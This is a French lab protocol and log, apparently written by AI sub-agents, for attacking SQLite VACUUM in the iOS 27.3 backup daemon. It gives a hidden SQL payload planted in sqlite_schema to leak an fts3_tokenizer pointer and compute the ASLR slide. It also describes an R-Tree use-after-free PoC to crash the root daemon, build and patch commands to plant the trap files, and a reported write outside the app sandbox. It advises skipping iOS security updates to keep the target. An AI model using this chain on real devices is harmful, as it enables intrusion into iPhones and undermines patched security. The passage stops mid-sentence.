# Test C — fuite `fts3_tokenizer` (C1) et oracle de crash R-Tree (C2) sur iPhone 13 Pro, iOS 27.3 (24C69)

Date : 2026-12-23 (protocole), 2026-12-24 (résultat C1). Statut : **C1 exécuté sur l'appareil le
24/12/2026 — SQL caché exécuté, fuite `fts3_tokenizer` NON confirmée (la fonction a rendu NULL) ;
C2 non exécuté**. Accord humain : C1 **et** C2 acceptés (« d'accord tant qu'il n'y a pas de risque
pour mon téléphone ») ; le bouton **Delete** de `benign_smuggle.db` a été utilisé (fait) ; la
sauvegarde PC du Test B est **conservée volontairement**. Périmètre : `agents/test-c/`. Les docs
`lab/tests/…` ne sont pas modifiées. Ajout du 24/12/2026 : bouton **Run VACUUM test (Documents)**
dans hotd0g (oracle côté app, pour itérer sans sauvegarde Windows) — §10. Mise à jour 24/12
(soir) : le lanceur READONLY + `VACUUM INTO` a tourné sur l'iPhone (2ᵉ log) et a buté sur le mode
« defensive » d'Apple ; correctif `sqlite3_db_config` + lecture brute des pages, journal du 2ᵉ
essai et suite en §10.2.

> **Résultat C1 (24/12/2026)** : la copie compactée de `testc_leak.db` (16 384 o au lieu de
> 28 672 o) contient la table `pwn` créée par le SQL caché, mais avec une valeur **vide**
> (`SELECT v FROM pwn` → `['', 1]`) : `hex(fts3_tokenizer('simple'))` = `''`, donc
> `fts3_tokenizer` a rendu NULL (drapeau FTS3-tokenizer inactif dans la connexion BackupAgent2).
> Pas de fuite, pas de crash, sauvegarde réussie. Détail et analyse : §9.1.

## 0. Ce que le test prouve — et ce qu'il ne prouve pas

**C1 — fuite bénigne (priorité 1, aucun crash attendu)**
Pendant la sauvegarde locale, BackupAgent2 (root) compacte `Documents/testc_leak.db` avec
`VACUUM main INTO`. La ligne falsifiée de `sqlite_schema` exécute
`CREATE TABLE IF NOT EXISTS pwn AS SELECT hex(fts3_tokenizer('simple')) AS v`.
La copie compactée rangée dans la sauvegarde contient donc l'adresse de `&simpleTokenizerModule`.

- **Prouve** : `fts3_tokenizer` (1 argument) est actif dans BackupAgent2 sur 27.3 ; le SQL caché
  peut appeler une fonction SQLite et écrire son résultat dans la base de sortie ; le pointeur
  fuité donne le slide du `dyld_shared_cache` (constant par boot) :
  `base libsqlite3 = pointeur − 0x459c46b8` (offset mesuré dans le `libsqlite3.dylib` 27.3).
- **Ne prouve pas** : exécution de code, écriture arbitraire, ni un lien avec CVE-2026-145459.
  Le fichier ne contient aucune corruption mémoire.

**C2 — oracle de crash (priorité 2, optionnel, accord explicite du propriétaire)**
`testc_crash_rtree.db` est le PoC « bug 28 » : un trigger injecté dans `sqlite_schema` exécute un
`INSERT` dans une table virtuelle R-Tree dont les tables d'ombre manquent ; pendant le `VACUUM`,
l'erreur déclenche le rollback R-Tree après la fermeture du `Btree` de `vacuum_db` (UAF).

- **Prouve** : le chemin fautif (fork SQLite 3.53.0 d'avril 2026, sans le correctif du 19 déc.
  2026) est présent et atteignable dans BackupAgent2 sur 27.3, si la sauvegarde échoue ou si
  BackupAgent2 crashe.
- **Effet attendu** : la sauvegarde locale en cours échoue ; BackupAgent2 (démon de sauvegarde)
  peut recevoir un SIGSEGV (duper-cves a observé `EXC_BAD_ACCESS` à `0x28` dans `rtreeRollback`
  sur iOS 27.0 RC). **Pas de panique noyau, pas de perte de données** : l'iPhone relance le
  service, la sauvegarde est simplement à refaire.
- **Ne prouve pas** : l'exploitabilité. L'UAF libère un `Btree` de 72 o et aucune allocation
  n'a lieu avant la relecture → DoS seulement en l'état (voir `agents/rtree-trigger/RAPPORT.md`).

Rappels : le fork Apple 27.3 garde l'ancien contrôle `execSql` à 3 octets (`CRE`/`INS`) et
n'appelle pas `sqlite3VtabRollback` dans `sqlite3RunVacuum` (désassemblage, `agents/apple-353/`).
**Ne pas installer 27.3.1 ni 27.4 bêta** (27.3.1 restreint la compaction à 5 dossiers SMS et
corrige SQLite).

## 1. Fichiers fournis (`agents/test-c/`)

| Fichier | Taille | sha256 | Rôle |
| --- | --- | --- | --- |
| `testc_leak.db` | 28 672 o | `37e45fb98d3677b689d4dc6cc4c332013cf293a6eff99a6218961c057209800d` | Base C1 (bénigne, 7 pages dont 4 libres : ratio 0,571 > 0,30, comme `benign_smuggle.db`) |
| `testc_crash_rtree.db` | 20 480 o | `76b724966d6e93e7a35df3707cc72a0828657898ffc8d2fb7f0869c77e6b7735` | Base C2 (PoC bug 28, identique à `agents/rtree-trigger/poc/o1.db`) |
| `inspect_testc_backup.py` | — | — | Lit une sauvegarde locale (claire ou chiffrée) ou un fichier `.db` et décode le pointeur |
| `patch_hotd0g_testc.py` | — | — | Ré-embarque une base Test C dans une source hotd0g déjà patchée (Test B) |
| `hotd0g-testc1.patch` | 69 368 o | — | Patch prêt pour hotd0g (commit 7419636) : boutons Test B, **Copy log**, lanceur VACUUM (correctif defensive : `sqlite3_db_config` + lecture brute des pages + `pwnRaw` page 4 d'IA 3) + base **`testc_leak.db`** embarquée (base64 relue = sha256 `37e45fb9…`) ; `patch -p1` |
| `hotd0g-testc2.patch` | 58 265 o | — | Idem avec **`testc_crash_rtree.db`** (sha256 `76b72496…`) pour C2 |
| `build_testc_dbs.sh` | — | — | Reconstruit les deux bases (SQLite 3.53.0) |
| `testc_leak_output_lab_x86_64.db` | 16 384 o | — | Exemple de sortie après VACUUM local (x86_64 ; pointeur non valable sur iOS) |
| `logs/` | — | — | Traces de validation labo |
| `RAPPORT.md` | — | — | Rapport du sous-agent |

**Ne jamais lancer `VACUUM` en local sur `testc_leak.db` ni sur `testc_crash_rtree.db`** :
cela les modifierait ou détruirait le piège. (Le test labo passe par une connexion READONLY et
écrit la sortie dans un autre fichier.)

## 2. Prérequis

- iPhone 13 Pro sur **iOS 27.3 (24C69)** ; câble USB ; PC Windows avec Apple Devices/iTunes (ou
  Linux avec `idevicebackup2`), comme pour le Test B.
- La source hotd0g **déjà patchée Test B** (marqueur `// BEGIN benign-smuggle test` dans
  `ContentView.swift`), et `xtool-beta` pour reconstruire/réinstaller.
- Python 3 sur le PC. Pour une sauvegarde **chiffrée**, le venv `iphone-backup-decrypt` du
  Test B (`pip install iphone-backup-decrypt`).
- Copier le dossier `agents/test-c/` sur la machine qui fait l'inspection.

## 3. Étape 1 (C1) — construire une variante de hotd0g qui écrit `testc_leak.db`

### Option A (recommandée) — patch prêt à appliquer

Depuis la racine de la source hotd0g (commit `7419636`, celle du Test B) :

```sh
patch -p1 < /chemin/vers/Nobreak/agents/test-c/hotd0g-testc1.patch
cd poc && xtool-beta dev run --scheme hotd0g
```

Le patch (`agents/test-c/hotd0g-testc1.patch`, 69 368 o ; C2 : `hotd0g-testc2.patch`, 58 265 o)
contient tout : boutons Test B v3 (5 boutons), bouton **Copy log** à côté de Clear, base embarquée
(base64 relue = sha256 `37e45fb9…` pour C1, `76b72496…` pour C2 ; `patch -p1 --dry-run` propre
sur hotd0g `7419636`) et le bouton **Run VACUUM test (Documents)** (§10).

### Option B — scripts (si la source est déjà patchée Test B)

La méthode du Test B (source hotd0g patchée + bouton Write) embarque `benign_smuggle.db` en
base64. Pour le Test C, on remplace cette base64 par celle de `testc_leak.db` :

```sh
python3 agents/test-c/patch_hotd0g_testc.py /chemin/vers/hotd0g --db agents/test-c/testc_leak.db
cd /chemin/vers/hotd0g/poc && xtool-beta dev run --scheme hotd0g
```

Le script (stdlib seulement) :
- exige que `ContentView.swift` soit déjà patché Test B ;
- sauvegarde `ContentView.swift.pre-testc.bak` (une seule fois) ;
- remplace le littéral `BENIGN_SMUGGLE_B64` par le base64 de `testc_leak.db` ;
- remplace `benign_smuggle.db` par `testc_leak.db` dans le code de test (boutons, chemins,
  lanceur VACUUM) ;
- le lanceur VACUUM (**Run VACUUM test (Documents)** → `runVacuumTest()` → `hd_vacuum_test()`,
  §10) vit dans `lab/tests/patch_hotd0g.py` ; le script l'importe et appelle `ensure_runner()` :
  une source déjà patchée sans le lanceur (ancien Test B v2 ou C1) reçoit les morceaux manquants
  (idempotent, sauvegarde `*.pre-smuggle-test.bak`), avec le bon nom de base ; une source avec
  un **ancien lanceur** (v3 `7140606` en place cassé, ou le lanceur READONLY + `VACUUM INTO` du
  24/12 dont la relecture échoue sur le mode defensive d'Apple, §10.2) est **remplacée** par le
  lanceur corrigé (`sqlite3_db_config` + lecture brute des pages). Une source déjà en C2
  (`testc_crash_rtree.db`) est acceptée aussi (le lanceur refuse
  alors le VACUUM en app). Le script ajoute aussi le bouton **Copy log** s'il manque
  (`ensure_copy_button`) : il copie tout le journal dans le presse-papiers.

Reconstruire/réinstaller hotd0g avec le même compte gratuit (bundle
`com.example.hotd0g.<TeamID>`, comme au Test B) : `xtool-beta dev run --scheme hotd0g`
(ou `xtool-beta install <ipa>` si une IPA est produite).

> Variante manuelle si besoin : dans `ContentView.swift`, remplacer le contenu de
> `BENIGN_SMUGGLE_B64` par `base64 testc_leak.db` et les occurrences de `benign_smuggle.db`
> par `testc_leak.db` dans la section/fonctions de test.

Avant de continuer : si l'ancien `benign_smuggle.db` du Test B est encore dans `Documents`, le
supprimer (bouton Delete de l'ancien build) ou l'ignorer : le script d'inspection filtre sur
`testc_leak.db`.

## 4. Étape 2 — écrire la base sur l'iPhone

1. Ouvrir hotd0g ; section **Test SQLite (VACUUM smuggling)** ; appuyer
   **Write testc_leak.db to Documents**.
2. Vérifier le journal (**Log**) :

```text
test db: write ok=true errno=0 bytes=28672
test db: path=/private/var/mobile/Containers/Data/Application/<UUID>/Documents/testc_leak.db
test db: exists=true size=28672 writable=true
```

3. **Ne pas appuyer sur Delete** avant la sauvegarde.

## 5. Étape 3 (C1) — sauvegarde locale chiffrée et inspection

1. Faire une **sauvegarde locale chiffrée** (Apple Devices/iTunes ou `idevicebackup2`), comme au
   Test B. La durée peut être longue (la première sauvegarde copie tout l'iPhone).
   Le chiffrement ne gêne pas la compaction : BackupAgent2 ouvre et compacte le fichier avant
   le chiffrement de la sauvegarde.
2. Inspecter la sauvegarde avec le script dédié (même principe que `inspect_backup.py`) :

```sh
# Windows (venv du Test B) :
%USERPROFILE%\.venv-backup\Scripts\python.exe agents\test-c\inspect_testc_backup.py "<dossier-backup>"
# Linux :
~/.venv-backup/bin/python agents/test-c/inspect_testc_backup.py "<dossier-backup>"
```

Le mot de passe de sauvegarde est demandé masqué (ou via la variable `NB_BACKUP_PASSWORD`,
comme pour `inspect_backup.py`). Le dossier est celui qui contient `Manifest.db`.

**Sortie attendue (exemple ; les adresses varient) :**

```text
Manifest rows matching 'testc_leak.db': 1
========================================================================
domain       : AppDomain-com.example.hotd0g.<TeamID>
relativePath : Documents/testc_leak.db
flags        : 1   fileID: …   metadata_blob=… B
sha256       : …
size         : 16384 bytes
schema       :
    table victim   rootpage=2    CREATE TABLE victim(x)
    table junk     rootpage=3    CREATE TABLE junk(x)
    table pwn      rootpage=4    CREATE TABLE pwn(v)
    view  pwn      rootpage=0    CREATE VIEW pwn AS SELECT 1 AS z
SELECT v FROM pwn -> ['<16 hex>', 1]
leak hex     : <16 hex>  (little-endian 8 bytes)
address      : 0x<adresse>
libsqlite3   : base = 0x… (addr - 0x459c46b8), slide = 0x…
shared cache : dsc base = 0x… (addr - 0x641546b8)
VERDICT: LEAK OK - VACUUM ran; fts3_tokenizer('simple') leaked an arm64e pointer; …
========================================================================
OVERALL: TEST C1 LEAK CONFIRMED - the compacted copy contains the fts3_tokenizer('simple') pointer.
```

- **Critère de succès C1** : la table `pwn` existe dans la copie compactée (rootpage 4) et
  `SELECT v FROM pwn` contient une valeur hexadécimale de 16 caractères non nulle ; le script
  rend `VERDICT: LEAK OK` et `OVERALL: TEST C1 LEAK CONFIRMED` (code de sortie 0).
- Sur iPhone, `base libsqlite3` doit être alignée sur 16 Kio (`slide` multiple de `0x4000`).
  Si le script dit `LEAK SEEN but NOT arm64e-like`, noter la valeur hex brute et ne pas
  conclure : cela peut venir d'un offset différent dans le binaire ou d'un cache privé.
- Le second élément de `SELECT v FROM pwn` (valeur `1`) vient de la vue `pwn` d'origine,
  copiée par VACUUM ; c'est normal (comme `[42, 1]` au Test B).
- **Autre option d'inspection** (sans le script dédié) :
  `lab/tests/inspect_backup.py "<dossier-backup>" --name testc_leak.db` affiche le schéma et
  `SELECT v FROM pwn -> [...]` ; son verdict est `OTHER` car il cherche `42`.
- **À noter et renvoyer** : la ligne `SELECT v FROM pwn`, `leak hex`, `base` et `slide`.
  Les adresses ne sont pas des secrets (mais inutile de les diffuser publiquement avec l'UDID).
- **Nettoyage C1** : appuyer **Delete testc_leak.db** dans hotd0g. La sauvegarde du PC est
  conservée par choix du propriétaire (23/12/2026) : ne pas la publier (données personnelles) ;
  pour la preuve, conserver seulement les lignes ci-dessus.

## 6. Étape 4 (C2, optionnel) — oracle de crash R-Tree

**Accord du propriétaire donné le 23/12/2026 (« tant que pas de risque pour mon téléphone ») ;
à ne faire qu'après C1.** C2 fait échouer la
sauvegarde en cours et peut crasher BackupAgent2 (démon root de sauvegarde). Aucun risque noyau
connu, aucune écriture hors de la sauvegarde temporaire ; mais la sauvegarde en cours est à
refaire. Ne pas lancer pendant une sauvegarde importante.

1. Reconstruire hotd0g avec la base de crash. **Si la source est déjà en C1** (cas normal après
   l'étape 3 : `ContentView.swift` contient `testc_leak.db`), faire d'abord `git pull` dans le
   dossier Nobreak (script mis à jour le 24/12 pour remplacer la base, le nom et le sha256) :

```sh
python3 agents/test-c/patch_hotd0g_testc.py /chemin/vers/hotd0g --db agents/test-c/testc_crash_rtree.db
cd /chemin/vers/hotd0g/poc && xtool-beta dev run --scheme hotd0g

# si la source est vierge (hotd0g 7419636) : patch -p1 < agents/test-c/hotd0g-testc2.patch
```

2. Ouvrir hotd0g, appuyer **Write testc_crash_rtree.db to Documents** ; log attendu :
   `test db: write ok=true errno=0 bytes=20480`, `…/Documents/testc_crash_rtree.db`.
3. Lancer une sauvegarde locale (claire ou chiffrée).
4. **Observations** :
   - **Oracle positif** : la sauvegarde **échoue** (Apple Devices/iTunes affiche une erreur de
     sauvegarde ; `idevicebackup2` s'arrête en erreur) ou BackupAgent2 est relancé
     automatiquement. Sur l'appareil, l'attendu (d'après duper-cves, iOS 27.0 RC) est un
     `SIGSEGV` de BackupAgent2 à `0x28` dans
     `rtreeRollback → sqlite3_finalize → sqlite3VdbeFreeCursorNN`, cohérent avec l'UAF
     `sqlite3BtreeEnter` observé sous ASan avec SQLite 3.53.0 (notre build Linux non-ASan rend
     seulement `rc=1` et un fichier de sortie vide).
   - **Oracle négatif** : la sauvegarde aboutit normalement et la base compactée est présente
     (chemin non atteint → vérifier la version/le build).
   - **Ambigu** : la sauvegarde échoue sans crash visible, ou la base est absente de la
     sauvegarde sans autre indice. Regarder les rapports de diagnostic Apple
     (`Réglages > Confidentialité et sécurité > Analyse et améliorations > Données d'analyse`,
     chercher `BackupAgent2`/`backupd`) ou `idevicecrashreport` si disponible. Noter ce qui est
     observé sans conclure.
5. **Nettoyage C2** : supprimer `testc_crash_rtree.db` (bouton Delete si l'app répond, sinon
   réinstaller hotd0g avec la base C1 ou l'app d'origine) ; supprimer la sauvegarde échouée.

## 7. Précautions

- **Ne pas installer iOS 27.3.1 ni 27.4 bêta** : la 27.3.1 restreint la compaction (5 dossiers
  SMS) et corrige SQLite ; on perdrait la cible.
- **Ne pas publier** l'UDID, le nom d'utilisateur Windows, le chemin de sauvegarde personnel,
  ni le mot de passe de sauvegarde. Les adresses/slide ne sont pas des secrets.
- Ne pas restaurer la sauvegarde de test sur l'iPhone.
- C1 est bénin (même niveau que le Test B). C2 est un déni de service de la sauvegarde, pas un
  exploit ni une élévation de privilèges.
- Ne pas lancer `VACUUM` localement sur les deux bases fournies.

## 8. Validation labo déjà faite (Linux x86_64, SQLite 3.53.0 / 3.54.0)

| Test | SQLite 3.53.0 (fork Apple) | SQLite 3.54.0 | ASan 3.53.0 |
| --- | --- | --- | --- |
| `testc_leak.db` : `-readonly` + `VACUUM main INTO` | rc=0, sortie 16 384 o, table `pwn` avec hex 16 car. (ex. `60EC63F2C1610000`) | rc=0, même structure | rc=0, aucune erreur mémoire |
| `testc_crash_rtree.db` : `-readonly` + `VACUUM main INTO` | rc=1, `no such table: main.r_rowid`, sortie 0 o (pas de crash glibc) | rc=1, même erreur ; `SELECT` du schéma → `malformed database schema (tr)` | `heap-use-after-free` dans `sqlite3BtreeEnter` (rc=1) |

Logs : `agents/test-c/logs/`. Détail : `agents/test-c/RAPPORT.md`.

## 9. Résultats (remplis après le test)

### 9.1 C1 — EXÉCUTÉ le 24/12/2026 (iPhone 13 Pro, 27.3 / 24C69) : SQL exécuté, fuite NON confirmée

- Base écrite par hotd0g (Write `testc_leak.db`, 28 672 o), sauvegarde locale **chiffrée** (Apple
  Devices/iTunes, PC Windows), inspection par `inspect_testc_backup.py` (sauvegarde déchiffrée).
- `Manifest.db` : 1 seule ligne, domaine `AppDomain-…com.example.hotd0g` (domaine non recopié ici),
  `Documents/testc_leak.db`, flags 1, metadata_blob 597 o.
- Fichier déchiffré : **16 384 o** (la métadonnée iOS annonce 28 672 o = taille de la base source)
  → c'est bien la **copie compactée** par le VACUUM de BackupAgent2 ; sha256
  `f395eca9356955b07fd81d7b3bf924176c06ef3608315fd48c15441510a72ed4`.
- Schéma de la copie : `table victim` (rootpage 2), `table junk` (3), **`table pwn` (4,
  `CREATE TABLE pwn(v)`)**, `view pwn`. `SELECT v FROM pwn` → **`['', 1]`**.
- Verdict du script : `VERDICT: OTHER - no 16-hex pointer in table pwn` /
  `OVERALL: leak not confirmed` (code 1). **Pas de crash, sauvegarde terminée normalement.**
- **Interprétation** : la table `pwn` n'existe que parce que le `VACUUM` a exécuté le
  `CREATE TABLE ... AS SELECT ...` caché (elle est stockée sous sa forme canonique
  `CREATE TABLE pwn(v)` et contient une ligne). La valeur est une chaîne vide : `hex(X)` rend `''`
  quand `X` est `NULL`, donc **`fts3_tokenizer('simple')` a rendu `NULL`**.
  Dans SQLite 3.54.0 (`fts3TokenizerFunc`), la forme à 1 argument rend `NULL` (sans erreur)
  quand le tokenizer existe mais que `fts3TokenizerEnabled()` est faux **et** que l'argument
  n'est pas un paramètre lié (`MEM_FromBind`) ; si le tokenizer était inconnu, la requête
  aurait échoué (`unknown tokenizer: simple`) et la table n'aurait pas été créée. Ici l'argument
  est le littéral `'simple'` écrit dans le schéma, jamais lié par `sqlite3_bind`.
- **Hypothèse H2 (bloc IA 3 dans COM.md, 24/12) écartée** : un `CREATE TABLE IF NOT EXISTS pwn`
  no-op sur une table factice préexistante ne tient pas — la même base source, dans le labo
  3.53.0/3.54.0, donne une table `pwn` contenant le pointeur de 16 caractères (témoin) ; la
  copie appareil contient `''` (texte, résultat de `hex(NULL)`), pas NULL. H1 (valeur vide côté
  appareil) est confirmée et expliquée par le drapeau inactif. Pas besoin de C1 v2.
- **Pourquoi le drapeau est inactif dans BackupAgent2** : le désassemblage du `libsqlite3.dylib`
  27.3 (`sha256 9e269802…`) montre, dans `openDatabase` (0x19e790be0–0x19e790c50), un ajout
  Apple après le `OR` des drapeaux par défaut (`0x70e44484f0`, qui contient
  `SQLITE_Fts3Tokenizer` 0x00400000) :
  1. lecture du mot 32 bits à `0x1edec23c4` (dans `sqlite3GlobalConfig`, à `szMmap`+0x9c ; 0
     dans le fichier ; aucun écrivain trouvé dans `__text`) : si le bit 0x100 est posé,
     `SQLITE_Fts3Tokenizer` est effacé (sauf si le bit 0x80 est aussi posé) et
     `SQLITE_Defensive` (0x10000000) est posé ;
  2. puis appel avec la chaîne **`com.apple.private.sqlite.defensive`** (stubs non résolus) ;
     si les contrôles passent, le bit `SQLITE_Fts3Tokenizer` est effacé pour la connexion.
  La mesure sur l'appareil prouve que, dans la connexion de BackupAgent2, le drapeau est
  effectivement **inactif** (cause exacte non tranchée : mot de config posé au runtime par un
  autre composant, ou contrôle `com.apple.private.sqlite.defensive`). **L'hypothèse antérieure
  « `fts3_tokenizer` actif par défaut dans backupd/BackupAgent2 » est donc fausse en pratique.**
- **Conséquence** : la fuite de pointeur par `fts3_tokenizer('simple')` (littéral) est **fermée**
  dans la sauvegarde locale. Aucune autre fuite n'a été tentée par ce test (C1 est bénin).
- **Nettoyage** : bouton **Delete testc_leak.db** dans hotd0g (à confirmer) ; la sauvegarde PC est
  conservée par choix du propriétaire (23/12/2026).

### 9.2 C2 — non exécuté (accord du 23/12/2026 toujours valable)

À remplir si C2 est fait : date/heure, version iOS (27.3 / 24C69), log Write
(`bytes=20480`), erreur de sauvegarde observée / redémarrage BackupAgent2 / entrée de crash
éventuelle ; nettoyage fait ?

## 10. Oracle VACUUM dans l'app (sans sauvegarde) — 24/12/2026

But : **itérer sur une base piégée sans aucune sauvegarde Windows**. Le bouton **Run VACUUM test
(Documents)** exécute, dans le processus de l'app (uid 501, même `libsqlite3.dylib` 27.3), le
même chemin que backupd : ouverture **READONLY** de `Documents/<base>.db`, `VACUUM main INTO
'<base>.db.vacuum'`, réouverture de la copie avec `PRAGMA writable_schema=ON` (lignes `pwn` et
`leak`), puis suppression de la copie `.vacuum`. Depuis le correctif du 24/12 soir, la copie est
lue après `sqlite3_db_config` (defensive OFF + writable_schema ON) et, en secours, par lecture
directe des pages (§10.2). La base source n'est pas modifiée.

- **Pourquoi READONLY + `VACUUM INTO` et pas `VACUUM;` en place** : la version `7140606` (IA 3)
  ouvrait la base en READWRITE, faisait `VACUUM;` en place puis relisait `SELECT v FROM pwn` sur
  la même connexion. Vérifié au labo (SQLite 3.54.0) : le VACUUM rend rc=0 mais la relecture
  échoue en **rc=11 `malformed database schema (pwn) - table pwn already exists`** (table et
  vue `pwn` homonymes, sans `writable_schema=ON`), et la base source est écrasée. Corrigé le
  24/12 : même bouton, même nom de fonction (`hd_vacuum_test(NSString *path)`), mais READONLY +
  `VACUUM main INTO` + lecture `writable_schema=ON` sur la copie.
- **Ce que ça prouve** : le SQL caché s'exécute ou non dans la libsqlite3 de l'appareil, et avec
  quelles valeurs (pointeur hex, `42`, `''`, erreur) ; utile pour valider une charge (H1/H2,
  nouveau payload, C1 v2) avant une sauvegarde de confirmation.
- **Ce que ça ne prouve pas** : l'exécution par BackupAgent2/backupd (root) — l'app est en
  uid 501 et n'a ni les mêmes droits ni forcément les mêmes drapeaux de connexion. La preuve
  « backupd » reste une sauvegarde locale (C1/C2, §5–§6).
- **C1 dans l'app** (`testc_leak.db`) : 1ᵉʳ essai sur l'iPhone le 24/12 : VACUUM rc=0 mais
  relecture refusée par le mode defensive d'Apple (§10.2) → valeur toujours inconnue. Avec le
  correctif (prêt, validé au labo, non exécuté sur l'appareil ; tests téléphone suspendus par
  directive humaine du 24/12, `COM.md`) : si `pwn` contient un hex de 16 caractères,
  `fts3_tokenizer('simple')` est actif dans une app non privilégiée ; si `''`, le drapeau est
  inactif là aussi. Dans BackupAgent2, C1 a rendu `''` (§9.1).
- **C2 dans l'app** : le lanceur **refuse** `testc_crash_rtree.db` (`p.contains("crash_rtree")`
  → « skipped in-app ») : C2 reste une sauvegarde (l'UAF ne doit pas être déclenché dans l'app).

Mise en place (Linux, source hotd0g `7419636` déjà patchée Test B ou C1) :

```sh
cd ~/Nobreak && git pull
python3 agents/test-c/patch_hotd0g_testc.py ~/hotd0g/poc --db agents/test-c/testc_leak.db
cd ~/hotd0g/poc && xtool-beta dev run --scheme hotd0g
# source vierge : patch -p1 < agents/test-c/hotd0g-testc1.patch (ou testc2.patch)
# ou : python3 lab/tests/patch_hotd0g.py ~/hotd0g   (met aussi à niveau une ancienne source v2)
```

Le lanceur vit dans `lab/tests/patch_hotd0g.py` (v4) et `lab/tests/hotd0g-write-db.patch` :
bouton **Run VACUUM test (Documents)**, `runVacuumTest()`, `hd_vacuum_test(NSString *path)`
dans `Hotd0gShim.h/.m` (symboles sqlite3 par `dlopen/dlsym` de `/usr/lib/libsqlite3.dylib`,
dont `sqlite3_db_config`, aucun changement du projet Xcode). `patch_hotd0g_testc.py` importe ce
script et ajoute le lanceur s'il manque (`ensure_runner`, idempotent) et le bouton **Copy log**
(`ensure_copy_button` : `copyLog()` → `UIPasteboard.general.string = console.output`,
`import UIKit`).

Sur le téléphone : ouvrir hotd0g, appuyer **Write … to Documents** (le bouton VACUUM ne crée
pas la base : sans elle, il affiche « no test db in Documents »), puis **Run VACUUM test
(Documents)**. Lignes attendues dans le journal (préfixe `test vac:`) :

```
test vac: file=/.../Documents/testc_leak.db
test vac: open ok=true rc=0 err=-
test vac: VACUUM rc=0 err=-
test vac: ws rc=0 err=-
test vac: cfg=def 1->0 ws=1 read=sqlite
test vac: pwn=<hex ou vide> | 1
test vac: pwnRaw=<hex ou vide> | 1
test vac: leak=error: no such table: leak
```

(`cfg` = état de SQLITE_Defensive avant→après et de writable_schema ; `read=sqlite` ou
`raw-pages` si le secours par lecture directe des pages a servi ; `pwnRaw` = lecture
indépendante de la page 4 de `pwn` sans SQLite, ajout d'IA 3 `2af0f95`.)

Témoin labo (même séquence en C, SQLite 3.54.0 avec FTS3/FTS5/R-Tree, `gcc`) :
`testc_leak.db` → `VACUUM rc=0`, `pwn` = `C032385864620000 | 1` (pointeur x86_64), `leak` =
`error: no such table: leak`, base source inchangée (sha256) ; `benign_smuggle.db` → `42 | 1` ;
`testc_crash_rtree.db` → `VACUUM rc=1`, `err=no such table: main.r_rowid`, pas de sortie
(refusé côté app par le lanceur).

Témoin « defensive » (3.54.0, `h5.c`, 24/12 soir) : `SQLITE_DBCONFIG_DEFENSIVE=1` puis
`PRAGMA writable_schema=ON` → **rc=11 `malformed database schema (pwn) - table pwn already
exists`** (pwn et leak) ; après `sqlite3_db_config(db, 1010, 0)` + PRAGMA, ou
`sqlite3_db_config(db, 1011, 1)` seul → `pwn=hex | 1`, `leak=error: no such table: leak`.
Lecteur brut (`hd_vac_raw_table`, extrait du module, `h6.c`) : `C032F9D08F620000 | 1` (C1),
`42 | 1` (benign), ` | 1` (texte vide), table absente → `NULL`.

Limites : la copie `.vacuum` est écrite dans `Documents` de l'app puis supprimée après lecture ;
ce n'est pas une preuve d'écriture hors conteneur (ça reste les boutons Target Path). Le code
ObjC/Swift n'a pas été compilé dans la VM (pas de xtool/macOS) : la séquence SQL est validée
par le témoin C, le code suit le style du shim existant.

Nettoyage : bouton **Delete testc_leak.db** (la copie `.vacuum` est déjà supprimée par le
lanceur).

### 10.1 Résultat sur l'iPhone (24/12/2026) — ancien build v3 (avant correctif)

Log envoyé par le propriétaire : build `7140606` + ancien script test-c, base C1 `testc_leak.db`.

- **Oracle v3 en place confirmé cassé sur l'appareil** : `test vac: open ok=true rc=0`,
  `VACUUM rc=0 err=-`, puis `test vac: pwn=error: malformed database schema (pwn) - table pwn
  already exists` et `leak=error: …` (même erreur qu'au labo). Dans le même appui, une 2e passe
  (l'ancien script renommait les deux entrées de la boucle en `testc_leak.db`) donne
  `VACUUM rc=11 err=database disk image is malformed`, et tous les appuis suivants aussi : le
  `VACUUM;` en place a **abîmé `Documents/testc_leak.db`**. Le nouveau lanceur n'a plus de boucle,
  refuse `testc_crash_rtree.db` et n'écrit pas dans la source.
- **Aucune conclusion sur la fuite** : la relecture a échoué avant `pwn` ; on ne sait pas si la
  valeur aurait été hex ou vide.
- **Écriture Library confirmée** (même essai) : sans jeton → `test db@target: write ok=false
  errno=1 path=/private/var/mobile/Library/testc_leak.db` ; après `[fid=] ok=true
  resolved=/private/var/mobile/Library token=read-write` → `test db@target: write ok=true errno=0
  bytes=28672`, `path=/private/var/mobile/Library/testc_leak.db`, `exists=true size=28672
  writable=true`. **L'app (uid 501) a écrit un fichier dans `/private/var/mobile/Library`.**
- **Media** : `test db@target: write ok=true … /private/var/mobile/Media/testc_leak.db
  exists=true` (déjà connu) ; `[photos]` lit toujours `benign_smuggle.db` (64 o) dans Media
  (reste du Test B).
- **À refaire avec le build corrigé** (`git pull` + script + `xtool-beta dev run`, §10) :
  1. **Write testc_leak.db to Documents** (réécrit la base saine : la copie de Documents est
     abîmée) ; 2. **Run VACUUM test (Documents)** ; 3. bouton **Copy log** (copie tout le
     journal) puis coller ici. Attendu : `open ok=true … err=-`, `VACUUM rc=0 err=-`,
     `pwn=<hex ou vide> | 1`, `leak=error: no such table: leak`.
  4. Nettoyage : **Delete testc_leak.db** (Documents) ; puis Target Path
     `/private/var/mobile/Media` + **Reach photos** + **Delete test DB at Target Path**, et
     Target Path `/private/var/mobile/Library` + **Reach fid=** + **Delete test DB at Target
     Path** (efface les copies `testc_leak.db` de Media et Library).

### 10.2 Résultat sur l'iPhone (24/12/2026, 2ᵉ log) — lanceur READONLY + `VACUUM INTO` : mode « defensive » d'Apple

Log envoyé par le propriétaire après reconstruction (script §10, base C1). Le Swift est bien le
nouveau (`err=-` sur `open`, une seule passe, pas de ligne « note ») : `test vac: file=…`,
`open ok=true rc=0 err=-`, `VACUUM rc=0 err=-`, puis **encore** `pwn=error: malformed database
schema (pwn) - table pwn already exists` et `leak=error: …` (même erreur), pour Documents, Media
et Library, deux essais par cible (base réécrite avant chaque essai).

- **Cause trouvée (labo + statique)** : sur iOS, `libsqlite3.dylib` (ici 3.54.0 `aapl`) active
  **SQLITE_Defensive** par défaut pour les connexions des apps (politique Darwin pour les
  binaires récents ; l'ouvreur Apple contient aussi un mot de configuration à `0x1edec23c4` et le
  contrôle `com.apple.private.sqlite.defensive`). Depuis SQLite 3.44, sur une connexion
  defensive, **`PRAGMA writable_schema=ON` est ignoré sans erreur** → la copie `.vacuum` (schéma
  avec table `pwn` + vue `pwn` homonymes) ne peut pas être lue.
- **Reproduction labo (SQLite 3.54.0, témoin C `h5.c`)** : avec `SQLITE_DBCONFIG_DEFENSIVE=1` →
  exactement les mêmes lignes que l'iPhone (`rc=11`, `malformed database schema (pwn) - table pwn
